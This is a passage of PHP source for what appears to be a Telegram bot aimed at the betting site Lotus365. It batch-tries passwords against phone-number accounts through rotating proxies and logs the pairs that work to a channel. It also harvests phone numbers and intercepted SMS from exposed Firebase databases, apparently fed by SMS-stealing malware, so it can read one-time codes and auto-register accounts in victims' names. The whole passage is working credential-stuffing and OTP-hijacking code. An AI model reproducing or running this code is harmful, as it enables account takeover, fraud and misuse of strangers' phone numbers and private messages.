                $loginPairs[$idx] = [
                    'phone' => $items[$idx]['phone'],
                    'pass' => $cands[$round],
                    'proxy' => $items[$idx]['proxy'] ?? null,
                ];
            }
            if (empty($loginPairs)) break;

            $roundRes = parallelLoginBatch($loginPairs, $uid, $runEpoch);
            if (isRunAborted($uid, $runEpoch)) {
                $cancelledMidRun = true;
                break;
            }

            $nextRem = [];
            foreach ($remIndices as $idx) {
                if (!isset($loginPairs[$idx])) {
                    $nextRem[] = $idx;
                    continue;
                }
                $triedPass = $loginPairs[$idx]['pass'];
                if (!empty($roundRes[$idx]['ok'])) {
                    $matchedPassByIdx[$idx] = $triedPass;
                    $matchedProxyByIdx[$idx] = $roundRes[$idx]['proxy'] ?? ($items[$idx]['proxy'] ?? null);
                    $items[$idx]['proxy'] = $matchedProxyByIdx[$idx];
                    $items[$idx]['status'] = 'ok';
                    $items[$idx]['ok_text'] = 'LOGGED IN';
                } else {
                    if (!empty($roundRes[$idx]['proxy'])) {
                        $items[$idx]['proxy'] = $roundRes[$idx]['proxy'];
                    }
                    $lastReasonByIdx[$idx] = $roundRes[$idx]['reason'] ?? 'REJECT';
                    $nextRem[] = $idx;
                }
            }
            $remIndices = $nextRem;
        }

        $failedInChunk = [];
        foreach ($chunkIndices as $idx) {
            if (!isset($matchedPassByIdx[$idx])) {
                $failedInChunk[] = $idx;
            }
        }

        if (!empty($failedInChunk) && !$cancelledMidRun && !isRunAborted($uid, $runEpoch)) {
            $maxIpRetries = min(max(1, $poolCount + 1), MAX_PROXY_LOGIN_TRIES);
            $stillFailedIdx = $failedInChunk;

            for ($ipStep = 1; $ipStep <= $maxIpRetries && !empty($stillFailedIdx); $ipStep++) {
                if (isRunAborted($uid, $runEpoch)) {
                    $cancelledMidRun = true;
                    break;
                }

                $stepPairs = [];
                $stepPxMap = [];
                foreach ($stillFailedIdx as $idx) {
                    $basePxIdx = (int)($items[$idx]['proxy_idx'] ?? $idx);
                    if ($poolCount > 0 && $ipStep <= $poolCount) {
                        $nextPx = $proxyPool[($basePxIdx + $ipStep) % $poolCount];
                    } else {
                        $nextPx = null;
                    }
                    $items[$idx]['proxy'] = $nextPx;
                    $stepPxMap[$idx] = $nextPx;
                    $usePass = $candidatesByIdx[$idx][0] ?? $fallbackPass;
                    $stepPairs[$idx] = [
                        'phone' => $items[$idx]['phone'],
                        'pass' => $usePass,
                        'proxy' => $nextPx,
                    ];
                }

                $nowF = microtime(true);
                if ($progMsgId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL)) {
                    $lastEdit = $nowF;
                    $pg = pickDisplayPage($termState, $uid);
                    edit_premium(
                        $chat_id,
                        $progMsgId,
                        liveScanTerminalParts($items, $checked, count($loggedIn), count($unlogin), $pg, $startTime, false, false, 'LIVE LOGIN SCANNER', 'LOGGED IN', 'REJECT'),
                        liveScanTerminalKeyboard($pg, $totalPages, false, 'login_page')
                    );
                }

                $stepRaw = runParallelCurlHandles(array_map(function ($pr) {
                    return buildLotusLoginHandle($pr['phone'], $pr['pass'], null, $pr['proxy']);
                }, $stepPairs), $uid, $runEpoch);

                if (isRunAborted($uid, $runEpoch)) {
                    $cancelledMidRun = true;
                    break;
                }

                $nextStillFailed = [];
                foreach ($stillFailedIdx as $idx) {
                    $r = $stepRaw[$idx] ?? ['raw' => '', 'code' => 0, 'errno' => 0, 'error' => '', 'json' => null];
                    $pxNow = $stepPxMap[$idx] ?? null;
                    if (isLoginSuccessResponse($r['code'], $r['raw'], $r['json'])) {
                        $matchedPassByIdx[$idx] = $stepPairs[$idx]['pass'];
                        $matchedProxyByIdx[$idx] = $pxNow;
                        $items[$idx]['proxy'] = $pxNow;
                        $items[$idx]['status'] = 'ok';
                        $items[$idx]['ok_text'] = 'LOGGED IN';
                    } else {
                        $lastReasonByIdx[$idx] = formatLoginFailureReason($r['code'], $r['raw'], $r['json'], $r['errno'], $r['error']);
                        $isHardAuthFail = ($r['code'] > 0 && $r['errno'] === 0 && in_array($r['code'], [400, 401, 403, 404, 422], true));
                        if (!$isHardAuthFail) {
                            $nextStillFailed[] = $idx;
                        }
                    }
                }
                $stillFailedIdx = $nextStillFailed;
            }
        }

        if ($cancelledMidRun || isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        $chunkUpserts = [];
        $chunkProxyLogs = [];
        foreach ($chunkIndices as $idx) {
            $phone = $items[$idx]['phone'];
            if (isset($matchedPassByIdx[$idx])) {
                $okPass = $matchedPassByIdx[$idx];
                $okProxy = $matchedProxyByIdx[$idx] ?? ($items[$idx]['proxy'] ?? null);
                $items[$idx]['proxy'] = $okProxy;
                $items[$idx]['status'] = 'ok';
                $items[$idx]['ok_text'] = 'LOGGED IN';
                $loggedIn[] = $phone . ' | ' . $okPass;
                $entry = ['phone' => $phone, 'password' => $okPass];
                $loggedInUpserts[] = $entry;
                $chunkUpserts[] = $entry;
                $pxLogItem = ['id' => $phone, 'proxy' => $okProxy];
                $proxyLogEntries[] = $pxLogItem;
                $chunkProxyLogs[] = $pxLogItem;
            } else {
                $showPass = $candidatesByIdx[$idx][0] ?? $fallbackPass;
                $reason = $lastReasonByIdx[$idx] ?? 'REJECT';
                $items[$idx]['status'] = 'fail';
                $items[$idx]['error'] = 'REJECT';
                $unlogin[] = $phone . ' | ' . $showPass . ' | ' . $reason;
            }
            $checked++;
        }

        if (!empty($chunkUpserts)) {
            upsertAccountsBulk($uid, $chunkUpserts);
        }
        if (!empty($chunkProxyLogs)) {
            recordIdProxyLoginBulk($uid, $chunkProxyLogs);
        }

        $termState['items'] = $items;
        $termState['done'] = $checked;
        $termState['success'] = count($loggedIn);
        $termState['failed'] = count($unlogin);
        setTerminalState($uid, $termState);

        $nowF = microtime(true);
        if ($progMsgId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL || $checked >= $total)) {
            $lastEdit = $nowF;
            $pg = pickDisplayPage($termState, $uid);
            edit_premium(
                $chat_id,
                $progMsgId,
                liveScanTerminalParts($items, $checked, count($loggedIn), count($unlogin), $pg, $startTime, false, false, 'LIVE LOGIN SCANNER', 'LOGGED IN', 'REJECT'),
                liveScanTerminalKeyboard($pg, $totalPages, false, 'login_page')
            );
        }
        if (function_exists('gc_collect_cycles')) @gc_collect_cycles();
    }

    if (!empty($loggedInUpserts)) {
        upsertAccountsBulk($uid, $loggedInUpserts);
    }
    if (!empty($proxyLogEntries)) {
        recordIdProxyLoginBulk($uid, $proxyLogEntries);
    }

    if ($cancelledMidRun) return;

    $inCount = count($loggedIn);
    $outCount = count($unlogin);
    $totalElapsed = max(0, time() - $startTime);

    $termState['items'] = $items;
    $termState['done'] = $checked;
    $termState['success'] = $inCount;
    $termState['failed'] = $outCount;
    $termState['completed'] = true;
    $termState['cancelled'] = false;
    setTerminalState($uid, $termState);

    if ($progMsgId) {
        $pg = pickDisplayPage($termState, $uid);
        edit_premium(
            $chat_id,
            $progMsgId,
            liveScanTerminalParts($items, $checked, $inCount, $outCount, $pg, $startTime, true, false, 'LIVE LOGIN SCANNER', 'LOGGED IN', 'REJECT'),
            liveScanTerminalKeyboard($pg, $totalPages, true, 'login_page')
        );
    }

    if ($inCount > 0) {
        $inFile = DATA_DIR . '/loggedin_' . $uid . '_' . time() . '.txt';
        file_put_contents($inFile, implode("\n", $loggedIn) . "\n");
        sendDocument($chat_id, $inFile, "✅ <b>Logged In Numbers ($inCount)</b>\nFormat: <code>number | password</code>");
        @unlink($inFile);
    }

    if ($outCount > 0) {
        $outFile = DATA_DIR . '/unlogin_' . $uid . '_' . time() . '.txt';
        file_put_contents($outFile, implode("\n", $unlogin) . "\n");
        sendDocument($chat_id, $outFile, "❌ <b>Unlogin / Failed Numbers ($outCount)</b>\nFormat: <code>number | password | reason</code>");
        @unlink($outFile);
    }

    $passSummary = $passTotal > 1
        ? ($passTotal . ' BULK PASSWORDS')
        : ($bulkPasswords[0] ?? $fallbackPass);

    send_premium($chat_id, [
        ['📋', null], [" LOGIN SCAN COMPLETE!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL CHECKED: $checked/$total (⏱ {$totalElapsed}s)\n", null],
        ['✅', null], [" LOGGED IN: $inCount\n", null],
        ['❌', null], [" REJECT / UNLOGIN: $outCount\n", null],
        ['🔑', null], [" PASSWORD(S) USED: ", null], [$passSummary, null, 'code'],
        ["\n━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function normalizeFirebase($url) {
    if (!$url) return null;
    $u = trim((string)$url, " \t\n\r\0\x0B\"',;[]()");
    if ($u === '') return null;
    if (!preg_match('#^https?://#i', $u)) {
        if (strpos($u, 'firebaseio.com') !== false || strpos($u, 'firebasedatabase.app') !== false) {
            $u = 'https://' . $u;
        } else {
            return null;
        }
    }
    if (strpos($u, 'firebaseio.com') === false && strpos($u, 'firebasedatabase.app') === false) return null;
    $u = rtrim($u, '/');
    while (substr($u, -5) === '.json') $u = rtrim(substr($u, 0, -5), '/');
    return $u;
}

function extractFirebaseUrlsFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    if (preg_match_all('#https?://[^\s"\'<>\]\)]+#i', $text, $m)) {
        foreach ($m[0] as $rawUrl) {
            $norm = normalizeFirebase($rawUrl);
            if ($norm) $found[$norm] = true;
        }
    }
    foreach (preg_split('/[\s,;]+/', $text) as $tok) {
        $norm = normalizeFirebase($tok);
        if ($norm) $found[$norm] = true;
    }
    return array_keys($found);
}

function extractFirebaseUrlsFromFile($fileId) {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) return null;
    return extractFirebaseUrlsFromText($content);
}

function fbGet($url, $timeout = 3) {
    $ch = curl_init($url);
    curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER=>true, CURLOPT_TIMEOUT=>$timeout, CURLOPT_CONNECTTIMEOUT=>1.5, CURLOPT_ENCODING=>'', CURLOPT_SSL_VERIFYPEER=>false]);
    $r = curl_exec($ch); $code = curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    if ($code != 200 || !$r || $r === 'null') return null;
    return json_decode($r, true);
}

function multiGetJson($urls, $timeout = FB_SCAN_TIMEOUT, $batchSize = BATCH_SIZE, $uid = 0, $runEpoch = null, $onProgress = null) {
    if (empty($urls)) return [];
    $out = [];
    $bs = max(1, (int)$batchSize);
    $totalUrls = count($urls);
    $doneCount = 0;

    foreach (array_chunk($urls, $bs, true) as $chunk) {
        if ($uid > 0 && isRunAborted($uid, $runEpoch)) break;
        $mh = curl_multi_init();
        if (function_exists('curl_multi_setopt')) {
            @curl_multi_setopt($mh, CURLMOPT_MAXCONNECTS, $bs);
        }
        $hs = [];
        foreach ($chunk as $k => $u) {
            $c = curl_init($u);
            curl_setopt_array($c, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => $timeout,
                CURLOPT_CONNECTTIMEOUT => min(1.5, (float)$timeout),
                CURLOPT_DNS_CACHE_TIMEOUT => 300,
                CURLOPT_ENCODING => '',
                CURLOPT_SSL_VERIFYPEER => false,
            ]);
            curl_multi_add_handle($mh, $c); $hs[$k] = $c;
        }
        $active = null;
        do {
            if ($uid > 0 && isRunAborted($uid, $runEpoch)) break;
            $mrc = curl_multi_exec($mh, $active);
            if ($active) curl_multi_select($mh, 0.01);
        } while ($active && $mrc == CURLM_OK);
        foreach ($hs as $k => $c) {
            $code = curl_getinfo($c, CURLINFO_HTTP_CODE); $b = curl_multi_getcontent($c);
            $out[$k] = ($code==200 && $b && $b !== 'null') ? json_decode($b, true) : null;
            curl_multi_remove_handle($mh, $c); curl_close($c);
            $doneCount++;
        }
        curl_multi_close($mh);
        if (is_callable($onProgress)) {
            $onProgress($doneCount, $totalUrls, $out);
        }
    }
    return $out;
}

function isExplicitlyOffline($st) {
    if ($st === false || $st === 0 || $st === '0') return true;
    if (is_string($st)) {
        $ls = strtolower(trim($st));
        if (in_array($ls, ['false', 'offline', 'inactive', 'off', 'disconnected', 'dead'], true)) return true;
    }
    return false;
}

function parseDevicesFromNodeData($data) {
    $res = ['ok' => false, 'total' => 0, 'online' => 0, 'devices' => []];
    if (!is_array($data)) return $res;
    $res['ok'] = true;

    if (isset($data['mobNo']) || isset($data['mob_no']) || isset($data['mobile']) || isset($data['phoneNumber']) || isset($data['phone'])) {
        $phone = null;
        foreach (['mobNo','mob_no','mobile','phoneNumber','phone'] as $f) {
            $phone = cleanPhone($data[$f] ?? '');
            if ($phone) break;
        }
        if ($phone) {
            $res['total'] = 1;
            $res['online'] = 1;
            $res['devices']['device_0'] = ['phone' => $phone, 'name' => $data['modelName'] ?? $data['model'] ?? 'device_0'];
            return $res;
        }
    }

    foreach ($data as $cid => $info) {
        if (!is_array($info)) continue;
        $res['total']++;
        $st = $info['status'] ?? ($info['online'] ?? null);
        if ($st !== null && isExplicitlyOffline($st)) continue;

        $phone = null;
        foreach (['mobNo','mob_no','mobile','phoneNumber','phone','sim1','simNumber','number'] as $f) {
            $phone = cleanPhone($info[$f] ?? '');
            if ($phone) break;
        }
        if (!$phone) {
            $phone = cleanPhone((string)$cid);
        }

        $res['online']++;
        $res['devices'][(string)$cid] = [
            'phone' => $phone,
            'name' => $info['modelName'] ?? $info['model'] ?? (string)$cid,
        ];
    }
    return $res;
}

function fastBatchScanFirebases($urls, $timeout = FB_SCAN_TIMEOUT, $concurrency = FB_SCAN_CONCURRENCY, $uid = 0, $runEpoch = null, $onStageProgress = null) {
    $results = [];
    if (empty($urls)) return $results;
    if ($uid > 0 && isRunAborted($uid, $runEpoch)) return $results;

    if (is_callable($onStageProgress)) $onStageProgress('CLIENTS', 0, count($urls));
    $clientUrls = [];
    foreach ($urls as $idx => $u) $clientUrls[$idx] = rtrim($u, '/') . '/clients.json';
    $clientsRes = multiGetJson($clientUrls, $timeout, $concurrency, $uid, $runEpoch, function ($d, $t) use ($onStageProgress) {
        if (is_callable($onStageProgress)) $onStageProgress('CLIENTS', $d, $t);
    });
    if ($uid > 0 && isRunAborted($uid, $runEpoch)) return $results;

    $needDevicesUrls = [];
    foreach ($urls as $idx => $u) {
        $parsed = parseDevicesFromNodeData($clientsRes[$idx] ?? null);
        if (!empty($parsed['devices'])) {
            $results[$idx] = ['ok' => true, 'devices' => $parsed['devices'], 'has_node' => true];
        } else {
            $needDevicesUrls[$idx] = rtrim($u, '/') . '/devices.json';
        }
    }

    if (!empty($needDevicesUrls)) {
        if (is_callable($onStageProgress)) $onStageProgress('DEVICES', 0, count($needDevicesUrls));
        $devicesRes = multiGetJson($needDevicesUrls, $timeout, $concurrency, $uid, $runEpoch, function ($d, $t) use ($onStageProgress) {
            if (is_callable($onStageProgress)) $onStageProgress('DEVICES', $d, $t);
        });
        if ($uid > 0 && isRunAborted($uid, $runEpoch)) return $results;
        foreach ($needDevicesUrls as $idx => $du) {
            $parsed = parseDevicesFromNodeData($devicesRes[$idx] ?? null);
            $hasNode = $parsed['ok'] || !empty($clientsRes[$idx]);
            $results[$idx] = [
                'ok' => !empty($parsed['devices']) || $hasNode,
                'devices' => $parsed['devices'],
                'has_node' => $hasNode,
            ];
        }
    }

    $needMessagesFallback = [];
    foreach ($urls as $idx => $u) {
        if (empty($results[$idx]['devices'])) {
            $needMessagesFallback[$idx] = rtrim($u, '/') . '/messages.json?shallow=true';
        }
    }

    if (!empty($needMessagesFallback)) {
        if (is_callable($onStageProgress)) $onStageProgress('MESSAGES', 0, count($needMessagesFallback));
        $shallowMsgs = multiGetJson($needMessagesFallback, $timeout, $concurrency, $uid, $runEpoch, function ($d, $t) use ($onStageProgress) {
            if (is_callable($onStageProgress)) $onStageProgress('MESSAGES', $d, $t);
        });
        if ($uid > 0 && isRunAborted($uid, $runEpoch)) return $results;
        $msgSampleUrls = [];
        foreach ($shallowMsgs as $idx => $mMap) {
            if (!is_array($mMap) || empty($mMap)) continue;
            $results[$idx]['ok'] = true;
            $base = rtrim($urls[$idx], '/');
            $sampleCount = 0;
            foreach (array_keys($mMap) as $cid) {
                $cidStr = (string)$cid;
                $phFromId = cleanPhone($cidStr);
                $results[$idx]['devices'][$cidStr] = ['phone' => $phFromId, 'name' => $cidStr];
                if (!$phFromId && $sampleCount < 40) {
                    $msgSampleUrls[$idx . ':::' . $cidStr] = $base . '/messages/' . rawurlencode($cidStr) . '.json?orderBy=%22$key%22&limitToLast=20';
                    $sampleCount++;
                }
            }
        }
        if (!empty($msgSampleUrls)) {
            $sampleRes = multiGetJson($msgSampleUrls, $timeout, BATCH_SIZE, $uid, $runEpoch);
            if ($uid > 0 && isRunAborted($uid, $runEpoch)) return $results;
            foreach ($sampleRes as $compKey => $msgs) {
                if (!is_array($msgs)) continue;
                [$idxStr, $cidStr] = explode(':::', $compKey, 2);
                $idx = (int)$idxStr;
                $ext = extractPhoneFromMsgs($msgs);
                if ($ext && isset($results[$idx]['devices'][$cidStr])) {
                    $results[$idx]['devices'][$cidStr]['phone'] = $ext;
                }
            }
        }
    }

    $missingPhoneMap = [];
    foreach ($results as $idx => $r) {
        if (empty($r['devices'])) continue;
        $base = rtrim($urls[$idx], '/');
        foreach ($r['devices'] as $cid => $d) {
            if (empty($d['phone'])) {
                $missingPhoneMap[$idx . ':::' . $cid] = $base . '/messages/' . rawurlencode((string)$cid) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }
    }

    if (!empty($missingPhoneMap)) {
        if (is_callable($onStageProgress)) $onStageProgress('PHONES', 0, count($missingPhoneMap));
        $msgsBatch = multiGetJson($missingPhoneMap, $timeout, BATCH_SIZE, $uid, $runEpoch, function ($d, $t) use ($onStageProgress) {
            if (is_callable($onStageProgress)) $onStageProgress('PHONES', $d, $t);
        });
        if ($uid > 0 && isRunAborted($uid, $runEpoch)) return $results;
        foreach ($msgsBatch as $compositeKey => $msgs) {
            if (!is_array($msgs)) continue;
            [$idxStr, $cid] = explode(':::', $compositeKey, 2);
            $idx = (int)$idxStr;
            $ext = extractPhoneFromMsgs($msgs);
            if ($ext && isset($results[$idx]['devices'][$cid])) {
                $results[$idx]['devices'][$cid]['phone'] = $ext;
            }
        }
    }

    $final = [];
    foreach ($urls as $idx => $u) {
        $devs = [];
        foreach ($results[$idx]['devices'] ?? [] as $cid => $d) {
            if (!empty($d['phone'])) {
                $devs[(string)$cid] = ['phone' => $d['phone'], 'name' => $d['name']];
            }
        }
        $final[$idx] = [
            'ok' => !empty($results[$idx]['ok']) || !empty($devs),
            'devices' => $devs
        ];
    }
    return $final;
}

function computePages($total) {
    $pages = [];
    for ($i=0; $i<$total; $i+=PAGE_SIZE) $pages[] = [$i, min($i+PAGE_SIZE, $total)];
    return empty($pages) ? [[0,0]] : $pages;
}

function getTerminalState($uid) { return loadJson('terminal_' . $uid . '.json', null); }
function setTerminalState($uid, $s) { saveJson('terminal_' . $uid . '.json', $s); }
function getUserManualPage($uid) { return loadJson('userpage_' . $uid . '.json', ['page'=>0,'set_at'=>0]); }
function setUserManualPage($uid, $pg) { saveJson('userpage_' . $uid . '.json', ['page'=>(int)$pg,'set_at'=>time()]); }
function clearUserManualPage($uid) { @unlink(DATA_DIR . '/userpage_' . $uid . '.json'); }

function pickDisplayPage($state, $uid) {
    $total = isset($state['items']) ? count($state['items']) : ($state['total'] ?? 0);
    $totalPages = count(computePages($total));
    if ($totalPages <= 1) return 0;
    $up = getUserManualPage($uid);
    if (!empty($up['set_at'])) return max(0, min($totalPages-1, (int)$up['page']));
    return max(0, min($totalPages-1, (int)($state['current_page'] ?? 0)));
}

function terminalParts($state, $pageIdx, $final = false) {
    if (isset($state['items']) && is_array($state['items'])) {
        return liveScanTerminalParts(
            $state['items'],
            $state['done'] ?? 0,
            $state['success'] ?? 0,
            $state['failed'] ?? 0,
            $pageIdx,
            $state['started_at'] ?? time(),
            $final || !empty($state['completed']) || !empty($state['cancelled']),
            !empty($state['cancelled']),
            $state['title'] ?? 'LIVE SCANNER',
            $state['ok_label'] ?? 'SUCCESS',
            $state['fail_label'] ?? 'REJECT'
        );
    }

    $parts = [];
    $devices = $state['devices'] ?? [];
    $total = $state['total'] ?? 0; $done = $state['done'] ?? 0;
    $success = $state['success'] ?? 0; $failed = $state['failed'] ?? 0;
    $cancelled = !empty($state['cancelled']);
    $isFinal = $final || !empty($state['completed']) || $cancelled;
    $pages = computePages($total); $totalPages = count($pages);
    $pageIdx = max(0, min($totalPages-1, $pageIdx));
    [$start, $end] = $pages[$pageIdx];
    $pNum = $pageIdx + 1;

    $startedAt = $state['started_at'] ?? time();
    $elapsed = max(0, time() - $startedAt);
    $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);

    $parts[] = ['🤖', null];
    $parts[] = [" LOTUS365 AUTO REGISTER [⏱ $timerStr] — PAGE $pNum/$totalPages\n", null];
    $parts[] = ["━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📊', null];  $parts[] = [" TOTAL: $total/UNLIMITED | ", null];
    $parts[] = ['✅', null]; $parts[] = [" SUCCESS: $success | ", null];
    $parts[] = ['❌', null];  $parts[] = [" REJECT: $failed\n\n", null];

    for ($i=$start; $i<$end; $i++) {
        $d = $devices[$i] ?? null; if (!$d) continue;
        $phone = $d['phone'] ?? 'N/A'; $st = $d['status'] ?? 'pending';
        $ipLabel = formatProxyLabelForLog($d['proxy'] ?? null);
        $parts[] = ['⭐', null];
        $parts[] = [" $phone [$ipLabel] ", null];

        if ($st === 'completed') {
            $parts[] = ['✅', null];
            $parts[] = [" SUCCESS\n", null];
        } elseif ($st === 'sending_otp') {
            $parts[] = ['📤', null];
            $parts[] = [" OTP SENDING\n", null];
        } elseif ($st === 'waiting_otp') {
            $parts[] = ['📨', null];
            $parts[] = [" OTP SENT\n", null];
        } elseif ($st === 'otp_found') {
            $parts[] = ['🔑', null];
            $parts[] = [" OTP FOUND\n", null];
        } elseif ($st === 'registering') {
            $parts[] = ['🔄', null];
            $parts[] = [" OTP SENT (VERIFYING...)\n", null];
        } elseif ($st === 'failed') {
            if (!$isFinal) {
                $parts[] = ['📨', null];
                $parts[] = [" OTP SENT (ACTIVE)\n", null];
            } else {
                $parts[] = ['❌', null];
                $parts[] = [" REJECT\n", null];
            }
        } else {
            $parts[] = ['⏳', null];
            $parts[] = [" PENDING\n", null];
        }
    }
    $parts[] = ["\n━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📈', null];
    $parts[] = [" PROGRESS: $done/$total | PAGE: $pNum/$totalPages\n", null];
    $parts[] = ['🏁', null];
    $parts[] = [$cancelled ? " CANCELLED\n" : ($isFinal ? " COMPLETE\n" : " WAVE PIPELINE RUNNING... ({$elapsed}S)\n"), null];
    return $parts;
}

function terminalKeyboard($pageIdx, $totalPages, $final = false, $prefix = 'term_page') {
    $rows = [];
    if ($totalPages > 1) {
        $nav = [];
        if ($pageIdx > 0) $nav[] = ['text'=>math_font('PREV'),'callback_data'=>$prefix . ':' . ($pageIdx-1),'style'=>'primary'];
        if ($pageIdx < $totalPages-1) $nav[] = ['text'=>math_font('NEXT'),'callback_data'=>$prefix . ':' . ($pageIdx+1),'style'=>'primary'];
        if ($nav) $rows[] = $nav;
    }
    if (!$final) $rows[] = [['text'=>math_font('CANCEL'),'callback_data'=>'term_cancel','style'=>'danger']];
    return $rows ? ['inline_keyboard'=>$rows] : null;
}

function renderTerminal($uid, $final = false, $force = false) {
    static $last = 0.0;
    if (!$final && !$force && (microtime(true)-$last) < PROGRESS_INTERVAL) return;
    $last = microtime(true);
    $s = getTerminalState($uid); if (!$s || empty($s['msg_id'])) return;
    $pg = pickDisplayPage($s, $uid);
    $s['current_page'] = $pg; setTerminalState($uid, $s);
    $totalCount = isset($s['items']) ? count($s['items']) : ($s['total'] ?? 0);
    $totalPages = count(computePages($totalCount));
    $prefix = $s['page_prefix'] ?? 'term_page';
    $parts = terminalParts($s, $pg, $final || !empty($s['completed']) || !empty($s['cancelled']));
    $kb = terminalKeyboard($pg, $totalPages, $final || !empty($s['completed']) || !empty($s['cancelled']), $prefix);
    edit_premium($s['chat_id'], $s['msg_id'], $parts, $kb);
}

function logToChannel($text) {
    if (!LOG_CHAT) return;
    tg('sendMessage', ['chat_id'=>LOG_CHAT,'text'=>$text,'parse_mode'=>'HTML']);
}

function logAccount($phone, $userId, $uid, $password = null, $proxyLabel = null) {
    if (!LOG_CHAT) return;
    $pass = ($password !== null && $password !== '') ? $password : getUserCustomPassword($uid);
    $u = getUser($uid) ?: [];
    $name = htmlspecialchars($u['name'] ?? 'User', ENT_QUOTES, 'UTF-8');
    $uname = !empty($u['username']) ? '@' . htmlspecialchars($u['username'], ENT_QUOTES, 'UTF-8') : 'N/A';
    $pxLine = $proxyLabel ? "🌐 <b>IP:</b> <code>" . htmlspecialchars($proxyLabel, ENT_QUOTES, 'UTF-8') . "</code>\n" : "";
    logToChannel("🎉 <b>LOTUS365 ACCOUNT CREATED</b>\n\n"
       . "📱 <b>PHONE:</b> <code>$phone</code>\n"
       . "🔑 <b>PASS:</b> <code>" . htmlspecialchars($pass, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . $pxLine
       . "🆔 <b>USER ID:</b> <code>$userId</code>\n\n"
       . "👤 <b>NAME:</b> $name\n"
       . "🏷 <b>USERNAME:</b> $uname\n"
       . "🆔 <b>TELEGRAM ID:</b> <code>$uid</code>");
}

function saveFirebaseUrl($url) {
    $p = DATA_DIR . '/firebase.txt';
    $existing = file_exists($p) ? array_map('trim', file($p)) : [];
    if (in_array($url, $existing)) return false;
    file_put_contents($p, $url . "\n", FILE_APPEND|LOCK_EX);
    return true;
}

/* ================= WAVE PIPELINE HELPERS (10-15 NUMBERS PER WAVE) ================= */

function sendOtpForWaveIndices(array $waveIndices, array &$term, array $proxyPool, $proxyCount, $uid, $runEpoch) {
    if (empty($waveIndices) || isRunAborted($uid, $runEpoch)) return;

    $pending = [];
    foreach ($waveIndices as $idx) {
        if (!isset($term['devices'][$idx])) continue;
        if (($term['devices'][$idx]['status'] ?? '') === 'completed') continue;
        $term['devices'][$idx]['status'] = 'sending_otp';
        $pending[$idx] = 1;
    }
    if (empty($pending)) return;

    setTerminalState($uid, $term);
    renderTerminal($uid, false, true);

    $maxOtpTries = max(3, $proxyCount > 0 ? min($proxyCount, 5) : 3);
    for ($try = 1; $try <= $maxOtpTries && !empty($pending); $try++) {
        if (isRunAborted($uid, $runEpoch)) return;

        $still = [];
        foreach (array_chunk($pending, OTP_SEND_BATCH_SIZE, true) as $chunk) {
            if (isRunAborted($uid, $runEpoch)) return;

            $mh = curl_multi_init();
            $hs = [];
            foreach ($chunk as $i => $attempt) {
                $px = $term['devices'][$i]['proxy'] ?? null;
                if ($try > 1 && $proxyCount > 0) {
                    $basePxIdx = (int)($term['devices'][$i]['proxy_idx'] ?? $i);
                    $px = $proxyPool[($basePxIdx + ($try - 1)) % $proxyCount];
                    $term['devices'][$i]['proxy'] = $px;
                }
                if (($term['devices'][$i]['status'] ?? '') !== 'completed') {
                    $term['devices'][$i]['status'] = 'sending_otp';
                }
                $hs[$i] = buildLotusSendOtpHandle($term['devices'][$i]['phone'], $px);
                curl_multi_add_handle($mh, $hs[$i]);
            }

            $active = null;
            do {
                if (isRunAborted($uid, $runEpoch)) break;
                $mrc = curl_multi_exec($mh, $active);
                if ($active) curl_multi_select($mh, 0.015);
            } while ($active && $mrc == CURLM_OK);

            foreach ($hs as $i => $ch) {
                $r = curl_multi_getcontent($ch);
                $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                curl_multi_remove_handle($mh, $ch);
                curl_close($ch);
                $j = json_decode((string)$r, true);
                $attempt = $chunk[$i];

                if (isOtpSentSuccess($code, $r, $j)) {
                    $term['devices'][$i]['status'] = 'waiting_otp';
                    $term['devices'][$i]['otp_sent_at'] = time();
                } else {
                    if ($try < $maxOtpTries) {
                        $still[$i] = $attempt + 1;
                    } else {
                        $term['devices'][$i]['status'] = 'waiting_otp';
                        $term['devices'][$i]['error'] = 'REJECT';
                    }
                }
            }
            curl_multi_close($mh);
            setTerminalState($uid, $term);
            renderTerminal($uid, false, true);
        }
        $pending = $still;
    }
}

function pollAndRegisterActiveWaveIndices(array $activeIndices, array &$term, array $proxyPool, $proxyCount, $activePass, $uid, array &$newCreatedUpserts, array &$newProxyLogs, $runEpoch) {
    if (empty($activeIndices) || isRunAborted($uid, $runEpoch)) return;

    $checkUrls = [];
    foreach ($activeIndices as $idx) {
        if (!isset($term['devices'][$idx])) continue;
        $dev = $term['devices'][$idx];
        if (($dev['status'] ?? '') === 'waiting_otp') {
            $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
            $checkUrls[$idx] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
        }
    }

    $newlyFound = [];
    $stateChanged = false;

    if (!empty($checkUrls)) {
        $msgsData = multiGetJson($checkUrls, 2.5, BATCH_SIZE, $uid, $runEpoch);
        if (isRunAborted($uid, $runEpoch)) return;

        foreach ($msgsData as $i => $msgs) {
            if (!is_array($msgs)) continue;
            $seen = $term['devices'][$i]['seen_keys'] ?? ($term['devices'][$i]['baseline'] ?? []);
            $sentAt = (int)($term['devices'][$i]['otp_sent_at'] ?? 0);
            $minTs = $sentAt > 0 ? ($sentAt - 10) : 0;

            foreach ($msgs as $mid => $msg) {
                $midStr = (string)$mid;
                if (in_array($midStr, $seen, true)) continue;

                $msgTs = extractMsgTimestamp($msg, $midStr);
                if ($minTs > 0 && $msgTs !== null && $msgTs < $minTs) {
                    continue;
                }

                $body = is_array($msg) ? extractMsgBody($msg) : (is_scalar($msg) ? (string)$msg : '');
                if ($body === '') continue;

                $otp = extractLotusOtp($body);
                if ($otp) {
                    $term['devices'][$i]['otp'] = $otp;
